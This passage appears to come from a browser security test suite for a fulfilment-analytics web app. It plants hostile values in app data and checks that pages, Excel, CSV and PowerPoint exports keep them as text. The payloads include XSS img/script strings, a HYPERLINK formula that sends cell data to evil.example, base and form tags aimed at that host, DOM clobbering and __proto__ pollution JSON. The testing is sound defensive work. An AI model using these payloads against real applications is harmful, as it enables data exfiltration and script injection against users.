  if (hasSu) { await p.evaluate(() => document.querySelector('#suAddBtn').click()); await sleep(200); await p.fill('[data-sua="cust"]', '=HYPERLINK("http://evil.example/?d="&A1,"x")' + H2); await p.fill('[data-sua="note"]', '</td><script>window.__xss=1<\/script>'); await p.fill('[data-sua="ord"]', '800'); await p.fill('[data-sua="ful"]', '0'); await p.evaluate(() => document.querySelector('#suAddSave').click()); await sleep(1000); }
  const su_m = await p.evaluate(() => { const m = (window.__T.S.standup.manual || [])[0], t = document.querySelector('#suText'), row = document.querySelector('table.su-top tr.su-man'); return { m: m ? { ord: m.ord, ful: m.ful } : null, txt: t ? t.textContent : '', row: row ? row.textContent : '', imgs: document.querySelectorAll('#page img[src="x"]').length, poll: ({}).polluted !== undefined || Object.keys(Object.prototype).length }; });
  check('stand-up fields and a hand-added order with payloads in every field: shown as text after save and re-render, never run', hasSu && (await xss()) === 0 && !dialogs.length && /onerror/.test(su_m.txt) && /HYPERLINK/.test(su_m.row) && su_m.imgs === 0 && !su_m.poll, JSON.stringify({ xss: await xss(), imgs: su_m.imgs, poll: su_m.poll }));
  check('business logic: an ordered KG of 1e309 is refused, and fulfilled KG can never exceed ordered KG', su_inf === 0 && su_m.m && su_m.m.ord === 500 && su_m.m.ful === 500, JSON.stringify({ su_inf, m: su_m.m }));
  // the deck with every slide on renders the stand-up, manual order and hostile customer names as text
  await p.click('[data-anseg="rcview"][data-v="deck"]'); await sleep(1200);
  await p.evaluate(() => { const all = window.__T2.DK.all.map((s) => s.key); localStorage.setItem('of_dk_cfg', JSON.stringify({ order: all, on: all })); }); await p.click('#tabs [data-page="overview"]'); await sleep(300); await p.click('#tabs [data-page="rca"]'); await sleep(1800);
  const dk_n = await p.evaluate(() => document.querySelectorAll('.dk-slide').length);
  check('deck with all ' + dk_n + ' slides (stand-up, top 10, full pictures, failure detail, optional slides): no payload ran', dk_n >= 20 && (await xss()) === 0 && !dialogs.length, 'xss=' + (await xss()));
  const dx = await p.evaluate(() => window.__T2.dkXlsxBlob().arrayBuffer().then((ab) => { const wb = XLSX.read(new Uint8Array(ab), { type: 'array', cellFormula: true }), FN = /^(SUM|SUMIFS|IF|OR|IFERROR|_xlfn\.XLOOKUP|INDEX|MATCH)$/;
    const safeF = (f) => { const t = String(f).replace(/'[^']*'!/g, 'R!').replace(/"[A-Za-z ,\/°%-]*"/g, '0'); if (/["@|]|HYPERLINK|cmd|http/i.test(t)) return false; return (t.match(/[A-Z_][A-Z0-9_.]*(?=\()/gi) || []).every((n) => FN.test(n)) && /^[A-Za-z0-9_$:.,()+\-*\/=<>&! ]*$/.test(t); };
    let f = 0, pay = 0, bad = []; wb.SheetNames.forEach((n) => { const ws = wb.Sheets[n]; Object.keys(ws).forEach((k) => { if (k[0] === '!') return; const c = ws[k]; if (c.f) { f++; if (!safeF(c.f)) bad.push(n + '!' + k + ' ' + c.f); } if (typeof c.v === 'string' && /HYPERLINK|onerror|^[=+@]/.test(c.v)) { pay++; if (c.f || c.t !== 's') bad.push(n + '!' + k + ' payload not text'); } }); });
    return { sheets: wb.SheetNames.length, f, pay, bad: bad.slice(0, 3) }; }));
  check('deck Excel export: hand-typed and imported payloads are text cells; the only formulas are the app’s own', dx.sheets > 10 && dx.pay > 0 && dx.bad.length === 0, JSON.stringify(dx));
  const dp = await p.evaluate(() => { const png = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=='; const F = window.__T2.dkPptxFiles(window.__T2.DK.slides.map(() => ({ png, w: 1, h: 1 }))), P = new DOMParser();
    const bad = Object.keys(F).filter((k) => /\.xml$|\.rels$/.test(k)).filter((k) => P.parseFromString(F[k], 'application/xml').getElementsByTagName('parsererror').length); return { parts: Object.keys(F).length, bad }; });
  check('deck PowerPoint: every XML part stays well-formed with hostile slide titles (attributes escaped)', dp.parts > 20 && dp.bad.length === 0, JSON.stringify(dp));
  // the daily scorecard (v1.30) with a hostile product and category name in the month: table, cell tips, title and the Targets dialog keep them as text
  await p.evaluate(() => { const R = window.__T.S.rows, last = R.reduce((m, r) => (r.d > m ? r.d : m), ''), ev = '<img src=x onerror="window.__xss=(window.__xss||0)+1">', keep = [];
    R.filter((r) => r.d.slice(0, 7) === last.slice(0, 7)).slice(0, 60).forEach((r, i) => { keep.push([r, r.p, r.c]); if (i % 2) r.c = ev + 'C'; else r.p = ev + 'P'; }); window.__scKeep = keep; localStorage.setItem('of_rc_view', '"score"'); });
  await p.click('#tabs [data-page="overview"]'); await sleep(300); await p.click('#tabs [data-page="rca"]'); await sleep(1500);
  const scHas = await p.evaluate(() => { const t = document.querySelector('table.sc-tbl'); return { t: !!t, found: !!t && /onerror/.test(t.textContent) && /onerror/.test(document.querySelector('.pagehead').textContent + t.innerHTML) }; });
  if (await p.$('#scTargets')) { await p.click('#scTargets'); await sleep(300); }
  const scIn = await p.evaluate(() => ({ imgs: document.querySelectorAll('img[src="x"]').length, dlg: !!document.querySelector('#modalRoot [data-sct]'), dlgTxt: /onerror/.test((document.querySelector('#modalRoot') || {}).textContent || '') }));
  await p.evaluate(() => { const b = document.querySelector('#modalRoot [data-close]'); if (b) b.click(); window.__scKeep.forEach((k) => { k[0].p = k[1]; k[0].c = k[2]; }); localStorage.setItem('of_rc_view', '"lines"'); });
  check('daily scorecard: a hostile product and category name in the month shows as text in the table, its cell tips, the title and the Targets dialog — nothing runs', scHas.t && scHas.found && scIn.dlg && scIn.dlgTxt && scIn.imgs === 0 && (await xss()) === 0 && !dialogs.length, JSON.stringify({ scHas, scIn, xss: await xss() }));
  // Source (v1.31): a hostile value in the item master's Source column stays text in the slicer, the Overview cards and the planning table
  await p.evaluate(() => { const T = window.__T, S = T.S, ev = '<img src=x onerror="window.__xss=(window.__xss||0)+1">'; window.__srcIm0 = S.im ? JSON.stringify(S.im) : null;
    const skus = [...new Set(S.rows.filter((r) => r.sku && r.sku !== '(none)').map((r) => r.sku))].slice(0, 30);
    S.im = { name: 'hostile-source', sheet: '', headers: ['ITEM CODE', 'Source'], codeCols: ['ITEM CODE'], descCols: [], attrs: [{ i: 0, label: 'Source', key: 'x_source', distinct: 2, use: true, slicer: true }], items: skus.map((c, i) => [[String(c).toUpperCase()], [], [i % 2 ? ev + 'S' : 'TAKWEEN']]), lossy: 0 };
    window.__T2.imPrepare(); window.__T2.rebuildIndex(); });
  await p.click('#tabs [data-page="overview"]'); await sleep(1200); await p.click('#tabs [data-page="forecast"]'); await sleep(1200);
  await p.evaluate(() => { const d = document.querySelector('#slicebar .dd[data-dim="srcg"]'); if (d) { const b = d.querySelector('button') || d; b.click(); } }); await sleep(400); // opened by script: the slicer bar can be folded away in this layout
  const srcIn = await p.evaluate(() => ({ grp: Object.values(window.__T2.psMix() || {}).map((m) => m.grp).join('|'), imgs: document.querySelectorAll('img[src="x"]').length, dd: !!document.querySelector('#slicebar .dd[data-dim="srcg"]'), plan: /onerror/.test((document.querySelector('table.src-plan') || {}).textContent || '') }));
  await p.keyboard.press('Escape'); await p.evaluate(() => { const T = window.__T; T.S.im = window.__srcIm0 ? JSON.parse(window.__srcIm0) : null; window.__T2.imPrepare(); window.__T2.rebuildIndex(); });
  check('Source: a hostile value in the item master’s Source column shows as text in the slicer, the Overview cards and the planning table — nothing runs', srcIn.dd && /onerror/.test(srcIn.grp) && srcIn.plan && srcIn.imgs === 0 && (await xss()) === 0 && !dialogs.length, JSON.stringify({ srcIn, xss: await xss() }));
  // the reason-code card (v1.32): the hostile customer, depot and item codes planted in the data show as text in every card
  await p.click('#tabs [data-page="overview"]'); await sleep(500); await p.click('#tabs [data-page="rca"]'); await sleep(2200);
  const rccCards = await p.evaluate(async () => { const w = (ms) => new Promise((r) => setTimeout(r, ms)), rows = [...document.querySelectorAll('.fd table.fd-tbl tr[data-fdrc]')].map((r) => r.getAttribute('data-fdrc')); let found = 0, opened = 0;
    for (const i of rows) { const r = document.querySelector('.fd table.fd-tbl tr[data-fdrc="' + i + '"]'); if (!r) continue; r.click(); await w(250); const m = document.querySelector('#modalRoot .modal'); if (m) { opened++; if (/onerror/.test(m.textContent)) found++; m.querySelector('[data-close]').click(); await w(100); } }
    return { rows: rows.length, opened, found, imgs: document.querySelectorAll('img[src="x"]').length }; });
  check('reason-code card: every card opens with the hostile customer, depot and item codes planted in the data shown as text — nothing runs', rccCards.rows > 0 && rccCards.opened === rccCards.rows && rccCards.found > 0 && rccCards.imgs === 0 && (await xss()) === 0 && !dialogs.length, JSON.stringify({ rccCards, xss: await xss() }));
  // the Command Center and a match trace (v1.33): the hostile codes planted in the data show as text in every level and in the trace
  await p.evaluate(() => localStorage.setItem('of_rc_view', '"cc"')); await p.click('#tabs [data-page="overview"]'); await sleep(500); await p.click('#tabs [data-page="rca"]'); await sleep(2600);
  const cmdSec = await p.evaluate(async () => { const w = (ms) => new Promise((r) => setTimeout(r, ms)), out = { cc: !!document.querySelector('.grid.cmd'), dims: 0, found: 0 };
    for (const d of ['bp', 'sku', 'dp', 'ch']) { const b = document.querySelector('[data-anseg="ccdim"][data-v="' + d + '"]'); if (!b) continue; b.click(); await w(1200); out.dims++; if (/onerror/.test((document.querySelector('.cmd-t4') || {}).textContent || '')) out.found++; }
    const r5 = document.querySelector('.cmd-t5 tbody tr[data-cc5]'); if (r5) { r5.click(); await w(500); const l = document.querySelector('#modalRoot .rcc-lines tbody tr'); if (l) { l.click(); await w(500); out.trace = !!document.querySelector('#modalRoot .au-steps'); } const c = document.querySelector('#modalRoot [data-close]'); if (c) c.click(); await w(200); }
    out.imgs = document.querySelectorAll('img[src="x"]').length; localStorage.setItem('of_rc_view', '"lines"'); return out; });
  check('Command Center and match trace: the hostile customer, SKU and depot codes planted in the data show as text in L4 (customers, SKUs, depots, channels) and in a trace — nothing runs', cmdSec.cc && cmdSec.dims === 4 && cmdSec.found > 0 && cmdSec.trace && cmdSec.imgs === 0 && (await xss()) === 0 && !dialogs.length, JSON.stringify({ cmdSec, xss: await xss() }));
  // the audit report (v1.34): hostile codes stay plain text cells — no formula, nothing evaluated — in every sheet
  const auX = await p.evaluate(() => { const sh = window.__T2.ptReport(window.__T.slice()), out = { sheets: sh.length, cells: 0, formulas: 0, hostile: 0 };
    sh.forEach((s) => { const ws = XLSX.utils.aoa_to_sheet(s[1]); Object.keys(ws).forEach((k) => { if (k[0] === '!') return; const c = ws[k]; out.cells++; if (c.f) out.formulas++; if (c.t === 's' && /onerror|HYPERLINK|^[=+@-]/.test(c.v)) out.hostile++; }); }); out.imgs = document.querySelectorAll('img[src="x"]').length; return out; });
  check('audit report (Excel): the hostile customer, SKU and depot codes in the data stay plain text cells in all ten sheets — no formula cell, nothing runs', auX.sheets === 10 && auX.cells > 50 && auX.formulas === 0 && auX.hostile > 0 && auX.imgs === 0 && (await xss()) === 0 && !dialogs.length, JSON.stringify({ auX, xss: await xss() }));
  // a tampered file: stand-up data with the wrong types and __proto__ / constructor keys
  const rs = await p.evaluate(() => { const evil = JSON.parse('{"days":{"__proto__":{"reason":"x"},"2026-09-24":{"team":"<img src=x onerror=\\"window.__xss=1\\">","reason":{"a":1}},"not-a-date":{"team":"x"}},"manual":"not an array","notes":{"__proto__":{"polluted":1},"constructor":{"x":1},"k":{"action":"<script>window.__xss=1<\/script>","status":"evil"}}}');
    const c = window.__T2.suClean(evil), c2 = window.__T2.suClean({ manual: [{ d: '2026-09-24', ord: 'Infinity', ful: -5, grp: 'evil', id: '<x>' }, { d: 'bad' }, 'str', null] }), c3 = window.__T2.suClean('garbage');
    window.__T.S.standup = c; return { days: Object.keys(c.days).join(','), manual: c.manual.length, notes: Object.keys(c.notes).join(','), st: c.notes.k.status, reason: typeof c.days['2026-09-24'].reason, m2: JSON.stringify(c2.manual), c3: JSON.stringify(c3), poll: ({}).polluted !== undefined || Object.keys(Object.prototype).length }; });
  await p.evaluate(() => { localStorage.setItem('of_rc_view', '"lines"'); localStorage.removeItem('of_dk_cfg'); }); await p.click('#tabs [data-page="overview"]'); await sleep(300); await p.click('#tabs [data-page="rca"]'); await sleep(1200);
  check('restore: a tampered file’s stand-up data is rebuilt field by field — no __proto__ / constructor keys, bad types and dates dropped, numbers bounded, no pollution, the page still renders', rs.days === '2026-09-24' && rs.manual === 0 && rs.notes === 'k' && rs.st === 'open' && rs.reason === 'string' && rs.m2 === '[{"id":"x","d":"2026-09-24","cust":"","p":"","c":"","s":"","fp":"","sku":"","ord":0,"ful":0,"grp":"","note":"","rc":"","by":"","at":""}]' && rs.c3 === '{"days":{},"manual":[],"notes":{},"codes":[]}' && !rs.poll && (await xss()) === 0 && !!(await p.$('#suText')), JSON.stringify(rs));
  const sc = await p.evaluate(() => { const o = window.__T2.scopedPayload({ p: ['Orvex'] }); return { has: 'standup' in o, board: 'board' in o, full: 'standup' in window.__T2.dataPayload() }; });
  check('information disclosure: stand-up notes and hand-added orders are saved with the full data but never go into a limited user’s copy', !sc.has && !sc.board && sc.full, JSON.stringify(sc));
  // the midnight rule and reason codes: tampered settings, hostile customer codes and times, unknown reason codes
  const nt = await p.evaluate(() => { const T2 = window.__T2, S = window.__T.S, keep = S.settings.night;
    S.settings.night = { on: 'yes', rev: 3 }; const yes = T2.nightCfg().on; /* a tampered "on" that is not true is off */
    S.settings.night = { on: true, rev: 3, end: '1e309', ex: ['<img src=x onerror="window.__xss=1">', { toString: null }, '__proto__'].concat(Array(200).fill('X')) };
    const c = T2.nightCfg(); const tm = [T2.timeMin('99:99'), T2.timeMin('<script>1:30</script>'), T2.timeMin(-1), T2.timeMin(Infinity), T2.timeMin({})];
    const cl = T2.suClean({ notes: { k: { rc: '<img src=x onerror="window.__xss=1">' } }, manual: [{ d: '2026-09-24', ord: 5, rc: 'constructor' }] });
    return { yes, end: c.end, nEx: c.ex.length, tm, rc: cl.notes.k.rc, mrc: cl.manual[0].rc, keep }; });
  await p.click('#tabs [data-page="overview"]'); await sleep(300); await p.click('#tabs [data-page="rca"]'); await sleep(1300);
  const nt2 = await p.evaluate(() => { const sec = [...document.querySelectorAll('#page section')].find((s) => /Delay loaded after midnight/.test(s.textContent)); return { sec: !!sec, imgs: sec ? sec.querySelectorAll('img').length : -1, shown: sec ? /onerror/i.test(sec.textContent) : false }; });
  await p.evaluate((k) => { window.__T.S.settings.night = k; window.__T2.rebuildIndex(); }, nt.keep);
  const rcc = await p.evaluate(async () => { const T2 = window.__T2, S = window.__T.S, H = '<img src=x onerror="window.__xss=1">=HYPERLINK("http://evil.example")';
    const big = { codes: [{ k: '__proto__', n: 'x' }, { k: 'cA', n: H }, { k: 'cB', n: H.toUpperCase() }, { k: 'cC', n: 'Transport' }, { k: 'zz', n: 'bad key' }, { k: 'cD', n: { a: 1 } }].concat(Array.from({ length: 300 }, (_, i) => ({ k: 'c' + i, n: 'Code ' + i }))), notes: { k1: { rc: 'cA' }, k2: { rc: 'cNOPE' } } };
    const c = T2.suClean(big); const keep = S.standup; S.standup = T2.suClean({ codes: [{ k: 'cA', n: H }], notes: keep && keep.notes || {}, manual: keep && keep.manual || [], days: keep && keep.days || {} });
    const s0 = document.querySelector('table.su-top tbody tr[data-suk]'); if (s0) S.standup.notes[s0.getAttribute('data-suk')] = { action: '', owner: '', status: 'open', rc: 'cA' };
    return { n: c.codes.length, proto: c.codes.some((x) => x.k === '__proto__'), dupCase: c.codes.filter((x) => /onerror/i.test(x.n)).length, builtin: c.codes.some((x) => x.n === 'Transport'), r1: c.notes.k1.rc, r2: c.notes.k2.rc, obj: c.codes.some((x) => x.k === 'cD') }; });
  await p.click('#tabs [data-page="overview"]'); await sleep(300); await p.click('#tabs [data-page="rca"]'); await sleep(1300);
  const rcc2 = await p.evaluate(() => { const sec = document.querySelector('table.su-top') && document.querySelector('table.su-top').closest('section'), rc = document.querySelector('table.su-rcsum'); return { imgs: (sec ? sec.querySelectorAll('img').length : -1) + (rc ? rc.closest('section').querySelectorAll('img').length : 0), shown: !!rc && /onerror/.test(rc.textContent), opt: [...document.querySelectorAll('table.su-top select.su-rc option')].some((o) => /onerror/.test(o.textContent)) }; });
  const rccx = await p.evaluate(() => window.__T2.dkXlsxBlob ? window.__T2.dkXlsxBlob().arrayBuffer().then((ab) => { const wb = XLSX.read(new Uint8Array(ab), { type: 'array', cellFormula: true }); let f = 0; wb.SheetNames.forEach((n) => { const ws = wb.Sheets[n]; Object.keys(ws).forEach((k) => { if (k[0] !== '!' && ws[k].f && /HYPERLINK/i.test(ws[k].f)) f++; }); }); return f; }) : 0);
  check('custom reason codes: a tampered list is rebuilt (at most 100, no __proto__, no duplicate or built-in names, unknown codes dropped); a hostile code name shows as text in the lists, the delta table and the deck Excel, never as markup or a formula', rcc.n === 100 && !rcc.proto && rcc.dupCase === 1 && !rcc.builtin && rcc.r1 === 'cA' && rcc.r2 === '' && !rcc.obj && rcc2.imgs === 0 && rcc2.shown && rcc2.opt && rccx === 0 && (await xss()) === 0 && !dialogs.length, JSON.stringify([rcc, rcc2, rccx]));
  // strix round 3 (its updated XSS skill): scriptless HTML injection, Unicode normalisation, second-order rendering
  const P3 = ['<base href="http://evil.example/">', '<form action="http://evil.example/"><button>go</button></form>', '<a id="__T2" name="__T2">clobber</a>', "<img src='http://evil.example/?", '＜h1 id="strix-nfkc"＞marker＜/h1＞'];
  await p.evaluate((P) => { const T2 = window.__T2, S = window.__T.S, st = T2.suClean(S.standup || {}); P.forEach((x, i) => { st.codes.push({ k: 'cS' + i, n: (x + ' ' + i).slice(0, 60) }); }); const d = Object.keys(st.days)[0] || '2026-09-24';
    st.days[d] = Object.assign({}, st.days[d] || {}, { team: P.join(' '), sync: P[4], blockers: P[1], reason: P[0] + P[3] }); const row = document.querySelector('table.su-top tbody tr[data-suk]'); if (row) st.notes[row.getAttribute('data-suk')] = { action: P[2], owner: P[4], status: 'open', rc: 'cS0' }; S.standup = st; }, P3);
  await p.click('#tabs [data-page="overview"]'); await sleep(300); await p.click('#tabs [data-page="rca"]'); await sleep(1300);
  const s3a = await p.evaluate(() => ({ base: document.querySelectorAll('base').length, form: document.querySelectorAll('form[action*="evil"]').length, nfkc: !!document.getElementById('strix-nfkc'), clob: document.querySelectorAll('a#__T2,[name="__T2"]').length, hooks: typeof window.__T2.suClean === 'function', imgs: [...document.images].filter((i) => /evil/.test(i.getAttribute('src') || '')).length, shown: /＜h1 id="strix-nfkc"＞/.test(document.body.textContent) && /<base href/.test(document.body.textContent) }));
  await p.click('[data-anseg="rcview"][data-v="deck"]'); await sleep(1200);
  const s3b = await p.evaluate(() => window.__T2.dkXlsxBlob().arrayBuffer().then((ab) => { const wb = XLSX.read(new Uint8Array(ab), { type: 'array', cellFormula: true }); let f = 0, txt = 0; wb.SheetNames.forEach((n) => { const ws = wb.Sheets[n]; Object.keys(ws).forEach((k) => { if (k[0] === '!') return; if (ws[k].f && /evil|HYPERLINK/i.test(ws[k].f)) f++; if (typeof ws[k].v === 'string' && /strix-nfkc|<base href|<form action/.test(ws[k].v)) txt++; }); }); return { f, txt, base: document.querySelectorAll('base').length, form: document.querySelectorAll('form[action*="evil"]').length, nfkc: !!document.getElementById('strix-nfkc') }; }));
  await p.evaluate(() => localStorage.setItem('of_rc_view', '"lines"')); await p.click('#tabs [data-page="overview"]'); await sleep(300); await p.click('#tabs [data-page="rca"]'); await sleep(1200);
  check('strix round 3 — scriptless HTML injection and Unicode normalisation: <base>, <form action>, DOM-clobbering id/name, dangling <img src=… and fullwidth ＜h1＞ in stand-up fields, actions and custom reason codes stay text on the page, the deck and its Excel (second-order); the test hooks are not clobbered; nothing is requested', s3a.base === 0 && s3a.form === 0 && !s3a.nfkc && s3a.clob === 0 && s3a.hooks && s3a.imgs === 0 && s3a.shown && s3b.f === 0 && s3b.txt > 0 && s3b.base === 0 && s3b.form === 0 && !s3b.nfkc && (await xss()) === 0 && !dialogs.length, JSON.stringify([s3a, s3b]));
  // depot cleaner: a tampered merge list, hostile depot and route names, and the limited user's copy
  const dmx = await p.evaluate(() => { const T2 = window.__T2, S = window.__T.S, H = '<img src=x onerror="window.__xss=1">';
    const c = T2.dmClean(JSON.parse('{"__proto__":"x","constructor":"y","Ok depot":"Route A","Bad":{"a":1},"Self":"Self","Num":5,"' + 'L'.repeat(200) + '":"z","Evil":"' + H.replace(/"/g, '\\"') + '"}'));
    const st = T2.dmStats(), d = st.filter((x) => x.state !== 'ok').concat(st)[0]; T2.dmSet([d.dp], H + ' route'); T2.rebuildIndex();
    const sc = T2.scopedPayload({ p: ['Orvex'] }), cr = T2.dmCleanRules([{ ch: '__proto__', dp: 'a', to: 'b' }, { ch: 'Retail', dp: 'constructor', to: 'b' }, { ch: 'Retail', dp: 'x', to: 'x' }, { ch: 'Retail', dp: { a: 1 }, to: 'b' }, { ch: 'Retail', dp: 'ok', to: H }, { ch: 'Retail', dp: 'ok', to: 'dup' }].concat(Array.from({ length: 900 }, (_, i) => ({ ch: 'Retail', dp: 'd' + i, to: 'r' })))); return { keys: Object.keys(c).sort().join(','), proto: ({}).x === undefined && Object.getPrototypeOf(c) === Object.prototype, evil: c.Evil, merged: (S.settings.depotRules || []).length, inScoped: !!(sc.depotRules && sc.depotRules.length), rules: cr.length, first: cr[0] && cr[0].dp, dupKept: cr.filter((r) => r.dp === 'ok').length }; });
  await p.click('#tabs [data-page="depot"]'); await sleep(900); await p.click('#tabs [data-page="data"]'); await sleep(1200);
  const dmy = await p.evaluate(() => { const sec = document.querySelector('.dm-tbl') && document.querySelector('.dm-tbl').closest('section'), vals = [...document.querySelectorAll('.dm-as, #dmAsList option')].map((i) => i.value).join(' '); return { sec: !!sec, imgs: sec ? sec.querySelectorAll('img').length : -1, shown: sec ? /onerror/.test(sec.textContent + vals) : false }; });
  await p.evaluate(() => { window.__T.S.settings.depotRules = []; window.__T2.rebuildIndex(); });
  await p.click('#tabs [data-page="rca"]'); await sleep(1300);
  check('depot cleaner: a tampered merge list or setup file is rebuilt (no __proto__ / constructor, text only, no self-merge, one rule per channel and depot, at most 500); a hostile route name shows as text on the Data page and the Depot page; the merge list travels with a limited user’s copy so their figures match', dmx.keys.split(',').sort().join(',') === ['Evil', 'Ok depot'].sort().join(',') && dmx.proto && /onerror/.test(dmx.evil) && dmx.merged >= 1 && dmx.inScoped && dmx.rules === 500 && dmx.first === 'ok' && dmx.dupKept === 1 && dmy.sec && dmy.imgs === 0 && dmy.shown && (await xss()) === 0 && !dialogs.length, JSON.stringify([dmx, dmy]));
  const cn = await p.evaluate(() => { const sec = (document.querySelector('.cn-ver') || {}).closest ? document.querySelector('.cn-ver').closest('section') : null; const T2 = window.__T2, F = T2.cnFacts(window.__T.slice(), ''), A = T2.cnAdvise(F), Rv = T2.cnReview(F, A), txt = T2.cnText(F, A, Rv, T2.cnVerdict(F, A, Rv));
    return { sec: !!sec, imgs: sec ? sec.querySelectorAll('img,script,svg[onload],iframe').length : -1, cards: sec ? sec.querySelectorAll('.cn-card').length : 0, txt: txt.length, req: performance.getEntriesByType('resource').filter((e) => /^https?:/.test(e.name)).length, ra: document.querySelectorAll('table.ra-tbl tbody tr').length > 0 && document.querySelectorAll('table.ra-tbl img, table.ra-tbl script, table.ra-tbl iframe, .ra-ledger img, .ra-mv img').length === 0 }; });
  check('the council: built from the page’s numbers in the browser (no AI service, no request); hostile customer names in the advisors’ points stay text', cn.sec && cn.imgs === 0 && cn.cards === 5 && cn.txt > 200 && cn.req === 0 && cn.ra && (await xss()) === 0 && !dialogs.length, JSON.stringify(cn));
  check('midnight rule and reason codes: tampered settings are bounded (a non-boolean “on” is off, window back to 09:00), entries that are not customer codes (markup, objects, __proto__, 200 junk values) are dropped, bad times are ignored, unknown reason codes are dropped', nt.yes === false && nt.end === 540 && nt.nEx <= 50 && nt.tm.every((x) => x === null) && nt.rc === '' && nt.mrc === '' && nt2.sec && nt2.imgs === 0 && nt.nEx === 0 && (await xss()) === 0 && !dialogs.length, JSON.stringify([nt, nt2]));
  await p.selectOption('#optTheme', 'abyss'); await sleep(300); await p.click('#tabs [data-page="customers"]'); await sleep(1000);
  const hl = await p.evaluate(() => { const t = [...document.querySelectorAll('#hlCuH svg text')].map((x) => x.textContent).join(' | '), cap = (document.querySelector('#hlCuH .hl-cap') || {}).textContent || ''; return { n: document.querySelectorAll('#hlCuH svg path').length, raw: /[<"]/.test(t), imgs: document.querySelectorAll('#hlCuH img, #hlCuH svg foreignObject').length }; });
  check('line figures: hostile customer names become SVG text and captions, never markup', hl.n > 5 && hl.imgs === 0 && (await xss()) === 0 && !dialogs.length, JSON.stringify(hl));
  await p.selectOption('#optTheme', 'light'); await sleep(300);

  console.log('\nFormula injection in downloads (CSV opened in Excel)');
  const bad = /^[=+\-@\t\r]/;
  const csvCells = (txt) => parseCsv(txt.replace(/^﻿/, '')).flat();
  const plainNum = (s) => /^[+-]?\d[\d,]*(\.\d+)?%?$/.test(s);
  async function grab(fn) { const [dl] = await Promise.all([p.waitForEvent('download', { timeout: 15000 }), fn()]); return fs.readFileSync(await dl.path(), 'utf8'); }
  await p.click('#tabs [data-page="customers"]'); await sleep(800);
  await p.click('#tabs [data-page="overview"]'); await sleep(800);
  const dEl = await p.$('.drill'); let drillCsv = '';
  if (dEl) { await dEl.click(); await sleep(500); for (const dv of ['bp', 'rows']) { const cb = await p.$('.drmodal [data-drdim="' + dv + '"]'); if (cb) { await cb.click(); await sleep(500); } const btn = await p.$('#modalRoot .modal button:has-text("Download CSV")'); if (btn) drillCsv += await grab(() => btn.click()); } await p.keyboard.press('Escape'); await sleep(300); }
  const dangerous = (txt) => csvCells(txt).filter((c) => bad.test(c) && !plainNum(c));
  check('drill-down CSV by customer and by row: payload names present but no cell starts with = + - @', /HYPERLINK|onerror/.test(drillCsv) && dangerous(drillCsv).length === 0, dangerous(drillCsv).slice(0, 2).join(' | '));
  await p.click('#tabs [data-page="data"]'); await sleep(800);
  const cmB = await p.$('#cmMiss'), imB = await p.$('#imMiss');
  const cmCsv = cmB ? await grab(() => cmB.click()) : '', imCsv = imB ? await grab(() => imB.click()) : '';
  check('“not in master” CSVs: no dangerous cell, quotes escaped', (!cmCsv || dangerous(cmCsv).length === 0) && (!imCsv || dangerous(imCsv).length === 0), dangerous(cmCsv + '\n' + imCsv).slice(0, 2).join(' | '));
  const xl = await p.evaluate(() => { const wb = window.__T2.xlBuild(Object.assign(window.__T2.xlPrefs(), { what: 'full', dims: ['bp'], raw: true, all: true }));
    // formulas the app writes itself (e.g. Fulfillment 360 SUMIFS / XLOOKUP) may only use known functions, cell refs and ""
    const FN = /^(SUM|SUMIFS|IF|OR|IFERROR|_xlfn\.XLOOKUP|INDEX|MATCH)$/;
    const safeF = (f) => { const t = String(f).replace(/'[^']*'!/g, 'R!').replace(/"[A-Za-z ,\/°%-]*"/g, '0'); if (/["@|]|HYPERLINK|cmd|http/i.test(t)) return false;
      const names = t.match(/[A-Z_][A-Z0-9_.]*(?=\()/gi) || []; return names.every((n) => FN.test(n)) && /^[A-Za-z0-9_$:.,()+\-*\/=<>&! ]*$/.test(t); };
    let f = 0, s = 0, bad = []; (wb.SheetNames || []).forEach((n) => { const ws = wb.Sheets[n]; Object.keys(ws).forEach((k) => { if (k[0] === '!') return; const c = ws[k];
      if (c.f) { f++; if (!safeF(c.f) && bad.length < 3) bad.push(n + '!' + k + ' ' + c.f); }
      if (typeof c.v === 'string' && /^[=+@]|onerror|<script|javascript:/i.test(c.v)) s += c.t === 's' ? 1 : 0; }); });
    return { f, s, bad }; }).catch((e) => ({ err: e.message, bad: ['err'] }));
  check('Excel export: payloads are written as text cells; the only formulas are the app’s own (known functions, cell references)', xl.bad && xl.bad.length === 0 && xl.s > 0, JSON.stringify(xl));

  console.log('\nPasswords and version');
  const pw = await p.evaluate(() => { const ok = window.__T2.pwOK; return { weak: ['password', 'Password1', '12345678', 'abcdefgh', '87654321', 'aaaaaaaa', 'takween2026', 'qwerty123', 'short'].filter((x) => ok(x)), strong: ['Owner#2026x', 'Viewer#2026', 'tide-gate-41'].filter((x) => !ok(x)), why: window.__T2.pwWhy('12345678') }; });
  check('weak passwords are refused (common ones, repeated characters, runs) and strong ones accepted', pw.weak.length === 0 && pw.strong.length === 0 && /too easy/.test(pw.why), JSON.stringify(pw));
  const cc = await p.evaluate(() => [window.__T2.csvCell('=1+1'), window.__T2.csvCell('-12.5'), window.__T2.csvCell(-3), window.__T2.csvCell('a,"b"'), window.__T2.csvCell('@x')].join('|'));
  check('csvCell neutralises formulas, keeps numbers and quotes commas', cc === "'=1+1|-12.5|-3|\"a,\"\"b\"\"\"|'@x", cc);
  const ver = await p.evaluate(() => ({ head: (document.getElementById('appVer') || {}).textContent }));
  const pkgV = JSON.parse(fs.readFileSync(path.join(ROOT, 'package.json'), 'utf8')).version;
  check('the header shows the version number from package.json', ver.head === 'v' + pkgV, ver.head + ' vs v' + pkgV);

  // v2.8.0: the Compiled Data builder reads three files a user picks. Hostile file names, customer names, descriptions and SKUs
  // (one named __proto__, one constructor, one toString) stay text on its card and in the review, are text cells in the built
  // Compiled Data, pollute nothing — and a tampered saved store is rebuilt in the right shape
  console.log('\nCompiled Data builder (v2.8.0)');
  {
    const MB = require('../tools/make-builder-files.cjs'), XT = 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet';
    const H = await p.evaluate(() => window.__T2.CB_OUT.slice()), low = (h) => String(h).trim().toLowerCase(), put = (o) => H.map((h) => (o[low(h)] === undefined ? '' : o[low(h)]));
